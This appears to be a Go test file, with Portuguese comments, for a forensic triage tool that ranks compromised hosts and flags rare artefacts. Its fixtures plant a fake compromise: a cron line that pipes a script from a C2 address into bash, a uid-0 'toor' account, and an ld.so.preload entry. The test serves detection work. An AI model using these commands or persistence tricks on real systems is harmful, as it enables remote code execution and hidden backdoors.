package analysis

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// coletaDe cria uma coleta falsa com o nome de máquina indicado.
func coletaDe(t *testing.T, host string, arquivos map[string]string) string {
	t.Helper()
	return coletaFalsaHost(t, "linux", host, host, arquivos)
}

func TestConsolidarOrdenaPorRiscoEApontaOQueERaro(t *testing.T) {
	comum := func(host string) map[string]string {
		return map[string]string{
			"arquivos/etc/passwd": "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\n",
			// igual em todas, a menos do nome da máquina
			"arquivos/etc/cron.d/backup":   "0 3 * * * root /usr/local/bin/backup --origem " + host + "\n",
			"processos/processos_proc.csv": procHdr + "1,0,systemd,0,2027-01-01T00:00:00Z,/usr/lib/systemd/systemd,false,aa,/sbin/init,/\n",
		}
	}
	var coletas []string
	for i := 1; i <= 5; i++ {
		host := fmt.Sprintf("srv-web%02d", i)
		arqs := comum(host)
		if i == 4 { // a atacada
			arqs["arquivos/etc/passwd"] += "toor:x:0:0::/root:/bin/bash\n"
			arqs["arquivos/etc/cron.d/atualiza"] = "* * * * * root curl http://203.0.113.9/a.sh | bash\n"
			arqs["arquivos/etc/ld.so.preload"] = "/usr/lib/libx.so\n"
		}
		coletas = append(coletas, coletaDe(t, host, arqs))
	}
	iocs := filepath.Join(t.TempDir(), "iocs.txt")
	os.WriteFile(iocs, []byte("203.0.113.9 # servidor C2\n"), 0o644)
	saida := t.TempDir()
	c, err := Consolidar(coletas, Opcoes{IOC: iocs, SemSigma: true}, "teste", saida, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(c.Maquinas) != 5 || c.Maquinas[0].Host != "srv-web04" || c.Maquinas[0].Posicao != 1 || c.Maquinas[0].IOCs == 0 {
		t.Fatalf("a atacada deveria vir primeiro: %+v", c.Maquinas)
	}
	if c.Maquinas[0].Risco.Pontuacao <= c.Maquinas[1].Risco.Pontuacao || c.Maquinas[0].RarosAltos < 2 || c.Maquinas[1].Raros != 0 {
		t.Errorf("risco/raros: %+v | %+v", c.Maquinas[0], c.Maquinas[1])
	}
	raros := map[string]ItemRaro{}
	for _, r := range c.Raros {
		raros[r.Categoria+"|"+r.Item] = r
		if len(r.Maquinas) != 1 || r.Maquinas[0] != "srv-web04" || r.De != 5 {
			t.Errorf("item raro inesperado: %+v", r)
		}
	}
	for _, quer := range []string{"Entradas de cron|/etc/cron.d/atualiza: * * * * * root curl http://203.0.113.9/a.sh | bash", "Contas com shell|toor (uid 0, /bin/bash)", "ld.so.preload|/usr/lib/libx.so"} {
		if _, ok := raros[quer]; !ok {
			t.Errorf("faltou o item raro %q; há: %v", quer, raros)
		}
	}
	// o cron de backup só muda no nome da máquina: não é raro
	for k := range raros {
		if strings.Contains(k, "backup") {
			t.Errorf("item comum apontado como raro: %s", k)
		}
	}
	if len(c.IOCs) != 1 || len(c.IOCs[0].Maquinas) != 1 || c.IOCs[0].Maquinas[0] != "srv-web04" || c.IOCs[0].De != 5 {
		t.Errorf("indicadores por máquina: %+v", c.IOCs)
	}
	arqs, err := c.Gravar(saida)
	if err != nil || len(arqs) != 2 {
		t.Fatalf("gravar: %v", err)
	}
	html, _ := os.ReadFile(arqs[0])
	for _, quer := range []string{"srv-web04/relatorio.html", "cron.d/atualiza", "1 de 5", "203.0.113.9"} {
		if !strings.Contains(string(html), quer) {
			t.Errorf("consolidado.html sem %q", quer)
		}
	}
	if _, err := os.Stat(filepath.Join(saida, "srv-web04", "relatorio.html")); err != nil {
		t.Error("relatório individual não gravado")
	}

	// com duas máquinas não há como falar em raridade, e isso é dito
	c, err = Consolidar(append(coletas[:1:1], filepath.Join(t.TempDir(), "nao-existe")), Opcoes{SemSigma: true}, "teste", "", nil)
	if err != nil || len(c.Raros) != 0 || len(c.Avisos) != 2 || !strings.Contains(strings.Join(c.Avisos, " "), "raridade não calculada") {
		t.Errorf("poucas máquinas: %v %+v", err, c.Avisos)
	}
}

func TestNormalizarItem(t *testing.T) {
	for de, para := range map[string]string{
		`\OneDrive Task-S-1-5-21-1111-2222-3333-1001 | C:\x.exe`: `\OneDrive Task-S-1-5-21-* | C:\x.exe`,
		`Svc_{9A1B2C3D-0000-4abc-8def-001122334455} |  C:\a.exe`: `Svc_{guid} | C:\a.exe`,
		`backup de WS-FIN-07 para \\nas\ws-fin-07`:               `backup de <host> para \\nas\<host>`,
	} {
		if got := normalizarItem(de, "ws-fin-07"); got != para {
			t.Errorf("%q -> %q, queria %q", de, got, para)
		}
	}
}
